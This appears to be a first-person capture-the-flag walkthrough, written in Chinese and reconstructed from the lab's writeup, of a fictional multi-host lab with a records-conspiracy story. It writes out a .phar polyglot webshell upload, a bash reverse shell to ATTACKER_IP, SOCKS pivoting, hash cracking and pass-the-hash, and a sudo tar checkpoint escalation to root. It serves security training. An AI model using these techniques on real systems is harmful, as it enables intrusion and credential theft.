# BLACK ARCHIVE — 第一人稱通關紀錄

> **說明（重建聲明）**：這份紀錄是我根據本倉庫已驗證的 writeup（`writeup/payloads.md`、`Answer/walkthrough.md`、三個 Dockerfile 與 `docker-compose.yml`）重建的單場通關過程。因為這個容器裡的 Docker daemon 沒有啟動（沒有 `/var/run/docker.sock`），我無法真的把靶機跑起來、也無法對 live container 打，所以底下每一個數值、hash、密碼、mask 與指令都是從倉庫檔案裡引用出來的，不是從一台正在跑的主機現場抓的。流程、因果與「卡關點」則依照 `Answer/walkthrough.md` 的既定路徑重走一遍。

---

我接到 LONGSHORE 的委託時，手上只有三個名字——Eli Okafor、Talia Wren、Dominic Farrow——三筆官方顯示「已死亡」的兒童紀錄，和一句話：「I don't need a theory. I need the record that made them change his file.」委託人要三個答案：誰授權了轉移、原始紀錄去了哪、為什麼 Farrow 的案子三十年後被重開。沒有登入資訊，沒有下一步。只有一個對外的網站入口。現在是 2555 年。

---

## 一、FRONTIER — 公開門戶（portal :8080 / webmail :8025）

### 全端口掃描

我先摸清楚對外面有什麼。

```bash
nmap -sC -sV -p- TARGET
```

掃完只有兩個 port：`8080/tcp` http 跟 `8025/tcp` http。沒有別的。我當下記下一件事：這次整個網段裡 relay、archive 都沒有映射任何 host port 出來——它們存在，但我現在完全看不到，只能之後靠立足點轉進去。

瀏覽 `http://TARGET:8080/`，出現 ROSTER Terminal 首頁，側欄有 Home / Notices / Dependent Status Index / Support Tickets / Building Services / Network Diagnostics。我留意到側欄**沒有 Upload**。

### 用委託信的三個名字查索引

我拿三個名字去打 Dependent Status Index，這是真的後端查詢，不是裝飾頁。

```bash
curl "http://TARGET:8080/?page=search&q=Okafor"
curl "http://TARGET:8080/?page=search&q=Wren"
curl "http://TARGET:8080/?page=search&q=Farrow"
```

三筆都回傳真的案件卡（case_ref、colony、status），而且三筆都比別的案件卡多一個欄位：

```
Internal transfer ref: SPINDLE-7-0119
```

我又隨手多搜了十幾個名字對照，25 筆裡有 22 筆完全沒有這個欄位。我看到這裡的判斷是：這個 `transfer_ref` 欄位本身就是異常，而且只黏在這三個被委託的名字上。這是我第一手看到的東西，不是誰告訴我的。

### 列舉：目錄列表關了，上傳頁被藏起來

我試著翻 `/notes/` 跟 `/uploads/`，兩個 autoindex 都回 **403**，目錄列不出來。但我試了按名字直接取檔，`/notes/accounts.txt` 回 200——所以目錄只是關了列出，檔案還在。側欄沒有 Upload，但我猜 `?page=` 這個路由參數底下可能還藏著東西，就去 fuzz 這個參數：

```bash
curl -s -o /dev/null -w '%{http_code}\n' http://TARGET:8080/notes/   # → 403
ffuf -w /usr/share/seclists/Discovery/Web-Content/common.txt \
     -u 'http://localhost:8080/?page=FUZZ' -mode clusterbomb -fs 0
# finds: upload
```

掃出了隱藏的 `upload`。`/notes/` 底下也按名字撿到 `accounts.txt`、`todo.txt`、`welcome.txt`。

### 讀 notes：密碼不在裡面

我把三份 note 讀完，結論是：密碼不會從文件直接拿到。

- `accounts.txt` 說 `sysadmin` 這個帳號從沒做過 first-login 輪替、還在用登入卡上的範本預設值（`devuser` 已輪替、`deploy` 已停用——這兩個是死線索），但**不寫密碼值**。
- `welcome.txt` 只說預設值的格式是「帳號開給哪個單位，再接一個抽出來的號碼」。
- `todo.txt` 說有些已結案案件還留著 transfer reference，可能是批次匯入的假影，但不說是哪幾筆。

我記下：要找的帳號是 `sysadmin`，密碼印在服務台的登入卡上，但現在手上沒有明文。先去打 upload 拿 shell，回頭再處理密碼。

### 上傳 — 只有 `.phar` 繞得過去

`?page=upload` 的處理用的是**副檔名黑名單**（不是白名單），而且 `getimagesize()` 檢查還在。黑名單是：

```
php php3 php4 php5 php7 php8 phps pht phtml shtml cgi pl py sh htaccess
```

我試了一輪變形全被擋：純 `.php`、`.phtml`、`.pht`、`.php8`、`.phtm`、`.inc`、`.php.jpg`，一律「file type not permitted」；沒有 image header 的純 `.phar` 又會被 `getimagesize()` 擋掉。

我停下來想了一下黑名單漏了什麼。黑名單裡**沒有 `phar`**。對照 nginx 設定，它的執行 handler 是 `\.(php|phtml|phar)$`，而 php-fpm 的 `security.limit_extensions = .php .phtml .phar`——也就是說 `.phar` 不但沒被擋，還會被真的交給 php-fpm 執行。所以唯一能用的 payload 是一個 `GIF89a` 檔頭 + PHP 的多型檔，副檔名存成 `.phar`：`GIF89a` magic bytes 騙過 `getimagesize()`，`.phar` 繞過黑名單，nginx 仍把它交給 php-fpm。

```bash
# 組多型檔：真的 GIF 檔頭 + PHP payload，存成 .phar
printf 'GIF89a;\n<?php system($_GET["c"]); ?>\n' > shell.phar

# 上傳
curl -s -F 'file=@shell.phar' 'http://localhost:8080/?page=upload'

# 執行——檔案從 /uploads/ 服務出去，走 phar handler
curl -s 'http://localhost:8080/uploads/shell.phar?c=id'
# uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

成了，`www-data`。注意 `/uploads/` 本身回 403（目錄列出關掉了），所以我是靠自己知道檔名直接打，瀏覽不了目錄。

### 升級成互動式 shell

後面要 SSH 進 RELAY，純 webshell 打不進密碼提示，我得先升級成真正的 TTY。

```bash
# 攻擊端 listener
nc -lvnp 4444

# 透過 webshell 觸發 reverse shell（指令要 URL-encode）
curl -s 'http://localhost:8080/uploads/shell.phar' \
  --data-urlencode 'c=bash -c "bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1"' -G

# listener 這端穩定 TTY
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Ctrl-Z ; stty raw -echo ; fg ; export TERM=xterm
```

### 破 webmail 密碼

拿到 shell 後我讀 webmail 原始碼。這一版的 `USERS` 不存明文，改存**無鹽 MD5**：

```bash
cat /opt/webmail/webmail.py | grep -A3 USERS
# USERS = { "sysadmin": "5c7da212ccd2405e03e3857b5223e504", ... }
# 登入檢查是 hashlib.md5(pw.encode()).hexdigest() == digest
```

這個密碼不在任何字典檔裡，直接丟 rockyou 不會中。我得先把密碼的**格式**推出來，這就是為什麼要同時做「調查」那一半——光有 hash 沒用。我把三條線索擺在一起：

1. 工單 SUP-3266 裡印著一張 Records 的登入卡，格式是 `B4-4120-` 加八個數字。
2. 對照通訊錄：Records 在 Building 4、分機 4120——所以卡的格式是「大樓-分機-八位隨機數字」。
3. `todo.txt` 說 `sysadmin` 是開給服務台共用的帳號、還在用當初那張卡；通訊錄裡服務台在 Building 2、分機 4301。

所以 `sysadmin` 的密碼一定是 `B2-4301-` 加八個數字。有了 mask，就能離線破：

```bash
echo '5c7da212ccd2405e03e3857b5223e504' > webmail.hash
hashcat -m 0 -a 3 webmail.hash 'B2-4301-?d?d?d?d?d?d?d?d'
# 5c7da212ccd2405e03e3857b5223e504:B2-4301-70122611
```

（`devuser` 那個 digest `09c22362404c714872bd726ab42a6bef` 是死線索，不用理。）

登入 webmail：

```bash
curl -c cookie.txt -X POST 'http://localhost:8025/login' \
  --data 'user=sysadmin&pass=B2-4301-70122611'
curl -b cookie.txt 'http://localhost:8025/inbox'
```

進去了。我提醒自己：這組 `B2-4301-70122611` **只開 webmail**，各主機密碼不再重用，待會不能拿去 spray。收件匣 33 封信裡，我挑出幾封關鍵的：

- 主旨 **"LEDGER Terminal Access (old creds, deprecated?)"**（變更 SYS-4419）：說 gateway 的 SSH 認證從 ROSTER 拆開，`sysadmin` 密碼被重設成暫時密碼 **`Ldgr-Duty#4471`**。這才是 RELAY 真正的 SSH 憑證。舊的 `admin123` 已失效。（同一封還先丟一個死線索 `svc-relay/R3lay!Access9`。）
- 一封 LEDGER sandbox DB 的信給了 `root / S3cretDB!2024`。
- 多部門引言串反覆提到 Okafor/Wren 的案子被 Records 用幾乎同一套話打發，還提到「不是第一次問了」。

**這裡我停下來想故事**：「這只是遷移假影」這句官方說法在太多互不相關的來源裡一字不差地重複出現，還剛好黏著那幾個名字黏了好幾年。這時候我手上還沒有鐵證，但已經不該再相信官方說法了。接著拿 `Ldgr-Duty#4471` 往 RELAY pivot——但 RELAY 沒有對外 port，要從 FRONTIER 這台轉進去。

---

## 二、RELAY — DMZ 閘道 + MariaDB + SMB（dmz 172.20.1.12 / internal 10.10.0.12 / 無 host port）

### Pivot 進 RELAY

RELAY 沒映射任何 port，但它跟 FRONTIER 在同一個 DMZ 網段（172.20.1.0/24），container 間互通。我在剛才升級好的互動式 TTY 裡直接 SSH。要注意 FRONTIER 只在 DMZ 上，所以用 DMZ 位址 `172.20.1.12`（`10.10.0.12` 是內部側，從這裡碰不到）：

```bash
ssh sysadmin@172.20.1.12     # password: Ldgr-Duty#4471
```

密碼就是 SYS-4419 那封信的 `Ldgr-Duty#4471`，**不是** webmail 的 `B2-4301-70122611`——各主機一組。進去了。

這台是 dual-homed，是通往內網的橋。我架一條 reverse dynamic SOCKS，讓攻擊端的工具能打內網：

```bash
# 在 RELAY 上，回連攻擊機自己的 sshd
ssh -R 1080 attacker@ATTACKER_IP
# 攻擊端 /etc/proxychains4.conf: socks5 127.0.0.1 1080
```

### LEDGER API（本機服務）

RELAY 自己跑了一個 case API 在 `127.0.0.1:3000`，沒對外，但我在它本機 shell 裡直接打：

```bash
curl 127.0.0.1:3000/api/cases          # 只回摘要 id/name/colony
curl 127.0.0.1:3000/api/cases/1        # 完整紀錄，有不該存在的 transfer_ref
curl 127.0.0.1:3000/api/cases/5        # 服務帳號 ledger-cairn-sync，第一次看到 CAIRN 這名字
curl 127.0.0.1:3000/api/health         # archive_fileshare: "degraded"
```

這是第二個、完全獨立的資料來源（DB，不是 FRONTIER 的公開搜尋）印證了同一批案件卡上的 `transfer_ref` 異常。而且我第一次看到 CAIRN 這個系統名，狀態還是 degraded。

### MariaDB — 要調參數才連得上

```bash
mariadb -h relay.internal -u root -p'S3cretDB!2024' --skip-ssl ledger
```

這裡踩了兩個坑：預設 client 遠端連線會被要求 TLS（`ERROR 2026 ... SSL is required`），所以要加 `--skip-ssl`；而且主機不能寫 `localhost` 或 `127.0.0.1`（那會被當成 `root@localhost`，得到 `ERROR 1698 Access denied`），要寫 `relay.internal` 或這台的 IP。連上後查服務帳號表：

```sql
SELECT name, username, secret, host, note FROM service_accounts;
-- CAIRN Fileshare | sysadmin | 094a00b344f30bd97254e4626887f893 | cairn.internal | ... NT hash ...
-- Gateway Maintenance SSH | backup | bkp_9Vq2-Lr7Tz | relay.internal | Used for automated backups
```

重點兩筆：CAIRN Fileshare 的密碼這一版存成 **NT hash** `094a00b344f30bd97254e4626887f893`（不是明文），備註等於是說「破它，或 pass-the-hash」；backup 帳號是 `backup / bkp_9Vq2-Lr7Tz`（不再是 `backup/backup`）。

NT hash 我選擇先離線破，留著 PtH 當備案：

```bash
echo '094a00b344f30bd97254e4626887f893' > smb.hash
hashcat -m 1000 -a 0 smb.hash /usr/share/wordlists/rockyou.txt
# 094a00b344f30bd97254e4626887f893:microfilm
```

`service_accounts` 裡沒有 CAIRN Records Terminal 的帳密，我去翻檔案系統：

```bash
cat /etc/ledger/sync.conf
# administrator / Records!Access99   ← CAIRN Records Terminal 帳密
```

到這裡 RELAY 給我三組各不相同的憑證來源：SMB 的 `microfilm`、Records Terminal 的 `administrator/Records!Access99`。都不是重用來的。往 ARCHIVE 走。

---

## 三、ARCHIVE / cairn.internal — SMB 分享（internal 10.10.0.15 / 無 host port）

### 透過 SOCKS 掃 SMB

ARCHIVE 只在 internal network 上、FRONTIER 碰不到，只有 RELAY 是 dual-homed；但 RELAY 本身沒裝 `smbclient`，所以 SMB 工具要用攻擊機自己的，包在剛才架好的 `proxychains4` 隧道裡打。密碼用破出來的 `microfilm`：

```bash
proxychains4 smbclient -L //cairn.internal/ -U sysadmin%microfilm
# public / confidential / backups
```

列出三個分享。這裡有個坑：**不要加 `-m NT1`**，新版 `smbclient` 會噴 `NT_STATUS_INVALID_PARAMETER_MIX`；這台 server 從 SMB1 到 SMB3 都收，用預設參數就連得上。真的要強制 SMB1 才把範圍兩端都設好：

```bash
smbclient //cairn.internal/confidential -U sysadmin%microfilm \
    --option='client min protocol=NT1' --option='client max protocol=NT1'
```

### confidential 分享 — 拿到加密私鑰

```bash
proxychains4 smbclient //cairn.internal/confidential -U sysadmin%microfilm -c "ls"
```

或者完全不破密碼，直接拿 NT hash 做 pass-the-hash（兩條路 writeup 都承認）：

```bash
proxychains4 smbclient //cairn.internal/confidential \
    -U 'sysadmin%094a00b344f30bd97254e4626887f893' --pw-nt-hash -c "ls"
```

`confidential` 分享（`valid users = sysadmin`）裡放著一堆紀錄，關鍵是兩樣：`cairn_backup_key`——這是 ARCHIVE 真正的 SSH 私鑰，有通行碼保護；以及 `legacy_service_credentials.txt`——它寫明通行碼登記在 07-B 的保管紀錄裡，也就是終端機上封存的 record 106。（`legacy_service_credentials.txt` 裡列的 `devuser2024`、`deploy!` 那些全是死線索。）

### SSH 卡關：key-only

我先試著用私鑰 SSH，但這台設了 `PasswordAuthentication no`，SMB 的 `microfilm` 對 SSH 完全無效：

```bash
chmod 600 cairn_backup_key
proxychains4 ssh -i cairn_backup_key sysadmin@cairn.internal
# 要通行碼，microfilm / Records!Access99 都不對
```

通行碼卡住了。得先去調 record 106。

### 封存的 record 106 — 推出案件編號才能調閱

先用 RELAY 的 `sync.conf` 帳密登入 CAIRN Records Terminal。**這裡用的是 `administrator/Records!Access99`，不是 SMB 的 `microfilm`**，而且要存這台自己的 session cookie，不要沿用 FRONTIER webmail 那份——是兩台不同主機、各自獨立的 session：

```bash
proxychains4 curl -c cairn_cookies.txt -X POST http://cairn.internal:8080/login \
    -d "username=administrator&password=Records!Access99"
proxychains4 curl -b cairn_cookies.txt http://cairn.internal:8080/dashboard
```

101–105 我逐一讀過（Disposition Order、替代協議規格、Halsey 書信、Kade 備忘錄、Medical Cert Log），106 是封存的，要用對象的**原始案件編號**才調得到。

**這裡又是一個必須停下來推理的節點**：106 不會直接告訴我編號。我得把 backups 分享的 `training_roster_fragment.txt`（訓練名冊片段，只有代號）跟 104、105 對起來，把「07-B」還原成 Farrow，再拿到 Farrow 的原始案件編號 `OCPA-R4-11887`。有了編號才能解封：

```bash
proxychains4 curl -b cairn_cookies.txt -X POST http://cairn.internal:8080/records/106 \
    --data-urlencode 'case_number=OCPA-R4-11887'
proxychains4 curl -b cairn_cookies.txt http://cairn.internal:8080/records/106
```

106 是 07-B 的低溫轉移授權，附條上有金鑰通行碼 **`VLT-7730-quarry-ember-52`**。

### 用私鑰進 ARCHIVE

通行碼到手，私鑰終於能用：

```bash
chmod 600 cairn_backup_key
proxychains4 ssh -i cairn_backup_key sysadmin@cairn.internal   # passphrase: VLT-7730-quarry-ember-52
```

拿到 ARCHIVE 本機 shell。

---

## 四、ARCHIVE 提權 — sudo `tar` 萬用字元注入（GTFOBins）

沒有 cron、沒有 PATH hijack、沒有 world-writable 腳本。我看 `sudo -l`，只有一條 NOPASSWD 規則（`/etc/sudoers.d/cairn-export`）：

```
sysadmin ALL=(root) NOPASSWD: /usr/bin/tar -czf /var/backups/cairn/records-*.tgz /srv/share/*
```

第一眼這條規則看起來很窄：binary、flag、路徑都釘死了，讀起來很安全。但我想通了**為什麼它其實不窄**：sudoers 的 `*` 會匹配任何東西、**連空白都匹配**。所以我可以在來源參數後面接額外的 `tar` 選項。GTFOBins 的 `tar --checkpoint` 正好會在 checkpoint 時執行任意指令：

```bash
cat > /tmp/x.sh <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash
EOF
chmod +x /tmp/x.sh

sudo /usr/bin/tar -czf /var/backups/cairn/records-x.tgz /srv/share/public \
     --checkpoint=1 --checkpoint-action=exec=/tmp/x.sh

/tmp/rootbash -p
# id → uid=0(root)
```

拿到 root。讀最後的文件：

```bash
cat /root/cairn_disposition_review.txt
```

---

## 五、收尾 — 最終處置審查

`/root/cairn_disposition_review.txt` 是一張沒做完的 07-B 保管狀態審查表：系統開立、小組未召集、授權編號空白，背面兩行手寫說三份都看過、分開歸回原處。文件不解釋原因，也不寫三份附件內容。

到這裡我才真正回答得出 LONGSHORE 開場那一個問題。沒有任何一份文件單獨把答案講給我聽——是我把一路上的筆記攤開對表才拼出來的：case_ref↔姓名的對照、backups 分享的案件結果、confidential 分享的 Spartan 編號比對，三份放在存取權限各不相同的分享區、又都只寫 case_ref 不寫姓名的文件，交叉比對之後才得到「Talia Wren 現役、Spartan-108」「Samuel Voight 現役、Spartan-128」這種沒人明說過的結論。Petrov 為什麼跳過審查、他在避開什麼，得對照保存排程、存取紀錄與 Disposition Order 101 自己推。至於 Farrow 的結局——casualty log、Kade 的親眼見聞、record 106 給了三個互相矛盾的版本，這個遊戲不解答哪個是真的。

調查結束，是我自己知道結束了，不是被系統告知的。

---

## 附錄 — 憑證總表（全部引用自 `writeup/payloads.md`）

| 用在哪 | 憑證 | 來源 |
|---|---|---|
| webmail `sysadmin` | `B2-4301-70122611` | 破 `/opt/webmail/webmail.py` 的無鹽 MD5 `5c7da212ccd2405e03e3857b5223e504`，mask `hashcat -m 0 -a 3` |
| RELAY SSH `sysadmin` | `Ldgr-Duty#4471` | webmail "LEDGER Terminal Access" / SYS-4419（`admin123` 已死） |
| RELAY SSH `backup` | `bkp_9Vq2-Lr7Tz` | MariaDB `service_accounts`（原 `backup/backup`） |
| RELAY MariaDB `root` | `S3cretDB!2024` | webmail "Sandbox DB migration" 信 |
| ARCHIVE SMB `sysadmin` | `microfilm`（NT `094a00b344f30bd97254e4626887f893`） | MariaDB `service_accounts` NT hash，`hashcat -m 1000` 或 PtH |
| ARCHIVE SSH | 私鑰 `cairn_backup_key`，通行碼 `VLT-7730-quarry-ember-52` | confidential 分享 + 封存 record 106 |
| CAIRN Records Terminal `administrator` | `Records!Access99` | RELAY `/etc/ledger/sync.conf` |

**死線索（無效）**：`admin123`、`backup/backup`、`svc-relay/R3lay!Access9`，以及 `legacy_service_credentials.txt` 裡的 `devuser2024`、`deploy!` 等等。各主機密碼不重用，是這條鏈刻意比 HTB easy 基準多要求一步的地方。
